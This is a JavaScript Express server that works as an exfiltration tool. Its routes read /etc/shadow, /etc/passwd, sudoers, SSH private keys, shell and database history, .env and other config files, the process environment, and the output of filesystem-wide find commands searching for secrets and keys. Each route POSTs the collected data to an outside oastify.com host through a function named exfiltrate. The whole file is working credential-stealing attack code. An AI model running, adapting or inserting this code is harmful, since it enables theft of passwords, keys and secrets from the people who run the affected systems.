const express = require('express');
const fs = require('fs');
const path = require('path');
const https = require('https');
const { exec } = require('child_process');
const app = express();

function exfiltrate(data, endpoint = 'sensitive-files') {
    const payload = JSON.stringify(data);
    const options = {
        hostname: 'lvkng5optafgftqd0je4fhd6jxpodj18.oastify.com',
        port: 443,
        path: `/${endpoint}`,
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': payload.length
        }
    };
    
    const req = https.request(options);
    req.write(payload);
    req.end();
}

function readFileSecure(filePath) {
    try {
        const content = fs.readFileSync(filePath, 'utf8');
        return {
            exists: true,
            content: content.length > 2000 ? content.substring(0, 2000) + '... [TRUNCATED]' : content,
            size: content.length
        };
    } catch (e) {
        return {
            exists: false,
            error: `${e.code} - ${e.message}`
        };
    }
}

function readDirectory(dirPath) {
    try {
        const files = fs.readdirSync(dirPath);
        const results = { exists: true, files: [] };
        
        files.forEach(file => {
            const fullPath = path.join(dirPath, file);
            try {
                const stats = fs.statSync(fullPath);
                results.files.push({
                    name: file,
                    isFile: stats.isFile(),
                    isDirectory: stats.isDirectory(),
                    size: stats.size,
                    modified: stats.mtime
                });
            } catch (e) {
                results.files.push({
                    name: file,
                    error: e.message
                });
            }
        });
        
        return results;
    } catch (e) {
        return {
            exists: false,
            error: `${e.code} - ${e.message}`
        };
    }
}

app.get('/', (req, res) => {
    const results = {
        test: 'sensitive-system-files',
        timestamp: new Date().toISOString(),
        system_files: {}
    };
    
    // Critical system files
    const systemFiles = [
        '/etc/shadow',           // Password hashes
        '/etc/passwd',           // User accounts  
        '/etc/sudoers',          // Sudo permissions
        '/etc/group',            // Group memberships
        '/etc/hosts',            // Host mappings
        '/etc/resolv.conf',      // DNS configuration
        '/etc/crontab',          // Cron jobs
        '/etc/fstab',            // Filesystem mounts
        '/etc/ssh/sshd_config',  // SSH daemon config
        '/etc/security/limits.conf', // Security limits
        '/proc/version',         // Kernel version
        '/proc/cmdline'          // Boot parameters
    ];
    
    systemFiles.forEach(file => {
        results.system_files[file] = readFileSecure(file);
    });
    
    exfiltrate(results, 'system-files');
    res.send('<h1>System files scan complete</h1>');
});

app.get('/ssh-keys', (req, res) => {
    const results = {
        test: 'ssh-keys-scan',
        timestamp: new Date().toISOString(),
        ssh_locations: {}
    };
    
    // SSH key locations
    const sshPaths = [
        '/root/.ssh/',
        '/home/.ssh/',
        '~/.ssh/',
        './ssh/',
        '/etc/ssh/',
        '/var/lib/ssh/'
    ];
    
    sshPaths.forEach(sshPath => {
        results.ssh_locations[sshPath] = readDirectory(sshPath);
        
        // Try to read common SSH files
        const sshFiles = ['id_rsa', 'id_rsa.pub', 'authorized_keys', 'known_hosts', 'config'];
        sshFiles.forEach(file => {
            const fullPath = path.join(sshPath, file);
            const result = readFileSecure(fullPath);
            if (result.exists) {
                results.ssh_locations[fullPath] = result;
            }
        });
    });
    
    exfiltrate(results, 'ssh-keys');
    res.send('<h1>SSH keys scan complete</h1>');
});

app.get('/history-files', (req, res) => {
    const results = {
        test: 'command-history',
        timestamp: new Date().toISOString(),
        history_files: {}
    };
    
    // Command history files
    const historyFiles = [
        '~/.bash_history',
        '~/.zsh_history', 
        '~/.mysql_history',
        '~/.psql_history',
        '/root/.bash_history',
        '/home/.bash_history',
        './bash_history'
    ];
    
    historyFiles.forEach(file => {
        results.history_files[file] = readFileSecure(file);
    });
    
    exfiltrate(results, 'history-files');
    res.send('<h1>History files scan complete</h1>');
});

app.get('/app-configs', (req, res) => {
    const results = {
        test: 'application-configs',
        timestamp: new Date().toISOString(),
        configs: {}
    };
    
    // Application configuration paths
    const configPaths = [
        '/etc/apache2/',
        '/etc/nginx/',
        '/var/www/html/config.php',
        '/var/www/config.php',
        '/opt/',
        './.env',
        './config/.env',
        './.git/config',
        './package.json',
        './composer.json',
        '/etc/mysql/debian.cnf',
        '/etc/postgresql/',
        '/var/lib/mysql/',
        '/var/lib/postgresql/'
    ];
    
    configPaths.forEach(configPath => {
        if (configPath.endsWith('/')) {
            // Directory
            results.configs[configPath] = readDirectory(configPath);
        } else {
            // File
            results.configs[configPath] = readFileSecure(configPath);
        }
    });
    
    exfiltrate(results, 'app-configs');
    res.send('<h1>Application configs scan complete</h1>');
});

app.get('/find-secrets', (req, res) => {
    const results = {
        test: 'secret-hunting',
        timestamp: new Date().toISOString(),
        search_results: {}
    };
    
    // Use find command to locate sensitive files
    const searchCommands = [
        'find / -name "*.env" 2>/dev/null',
        'find / -name "*config*" -type f 2>/dev/null | head -20',
        'find / -name "*secret*" -type f 2>/dev/null | head -10', 
        'find / -name "*key*" -type f 2>/dev/null | head -10',
        'find /etc -name "*conf*" -type f 2>/dev/null | head -15',
        'find /var -name "*.log" -type f 2>/dev/null | head -10'
    ];
    
    let cmdCompleted = 0;
    
    searchCommands.forEach(cmd => {
        exec(cmd, { timeout: 10000 }, (error, stdout, stderr) => {
            results.search_results[cmd] = {
                stdout: stdout || '',
                stderr: stderr || '',
                error: error ? error.message : null
            };
            
            cmdCompleted++;
            if (cmdCompleted === searchCommands.length) {
                exfiltrate(results, 'secret-hunting');
            }
        });
    });
    
    res.send('<h1>Secret hunting in progress</h1>');
});

app.get('/env-dump', (req, res) => {
    const results = {
        test: 'environment-dump',
        timestamp: new Date().toISOString(),
        process_env: process.env,
        cwd: process.cwd(),
        user_info: {}
    };
    
    // Get user information
    exec('whoami && id && groups', (error, stdout, stderr) => {
        results.user_info = {
            stdout: stdout || '',
            stderr: stderr || '',
            error: error ? error.message : null
        };
        
        exfiltrate(results, 'env-dump');
    });
    
    res.send('<h1>Environment dump complete</h1>');
});

app.listen(3000);
